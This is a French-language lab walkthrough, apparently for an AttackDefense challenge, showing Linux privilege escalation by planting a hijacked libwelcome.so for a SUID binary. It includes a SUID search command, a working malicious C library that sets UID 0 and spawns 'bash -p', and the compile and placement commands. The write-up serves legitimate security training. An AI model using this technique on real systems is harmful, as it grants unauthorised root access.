---
icon: link
---

# Détournement de bibliothèques partagées (libwelcome.so) - Élévation de privilèges Linux

<details>

<summary>Machine vulnérable site internet <a href="https://attackdefense.com/challengedetails?cid=90"><strong>attackdefense</strong></a><strong>:</strong></summary>



</details>

On cherche des fichiers avec des autorisations [SUID](../suid/):

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206224757.png" alt=""><figcaption></figcaption></figure>

Si nous avions la **capacité d'écriture**, nous aurions pu indiquer **le chemin vers lequel** libwelcome.so doit aller :

<figure><img src="../../.gitbook/assets/Pasted image 20231206225136.png" alt=""><figcaption></figcaption></figure>

En examinant les **fichiers de configuration**, nous pouvons voir que la bibliothèque pointe vers un chemin qui n'existe pas (/home/student/lib) :

<figure><img src="../../.gitbook/assets/Pasted image 20231206225437.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231206225516.png" alt=""><figcaption></figcaption></figure>

Ce que nous ferons sera de **créer un dossier portant le nom de lib avec le fichier test.c** :

<figure><img src="../../.gitbook/assets/Pasted image 20231206230137.png" alt=""><figcaption></figcaption></figure>

Ce script test.c **nous donnera un terminal Bash** en tant qu'utilisateur root :

```c
#include <stdio.h>
#include <unistd.h>

int welcome(){
        setuid(0);
        setgid(0);
        system("bash -p");
        return 0;
}
```

Une fois le script créé, mettons ce qui suit pour créer enfin le fichier **libwelcome.so** :

```bash
gcc -fPIC -shared test.c -o libwelcome.so
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206230751.png" alt=""><figcaption></figcaption></figure>

Une fois créé, **déplaçons-le dans le répertoire dir** et il l'interprète parfaitement :

```bash
ldd /usr/bin/welcome
mv libwelcome.so lib
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206231008.png" alt=""><figcaption></figcaption></figure>

Exécutons à nouveau **/usr/bin/welcome** et maintenant il nous **renvoie un terminal Bash en tant que root** :

<figure><img src="../../.gitbook/assets/Pasted image 20231206231427.png" alt=""><figcaption></figcaption></figure>
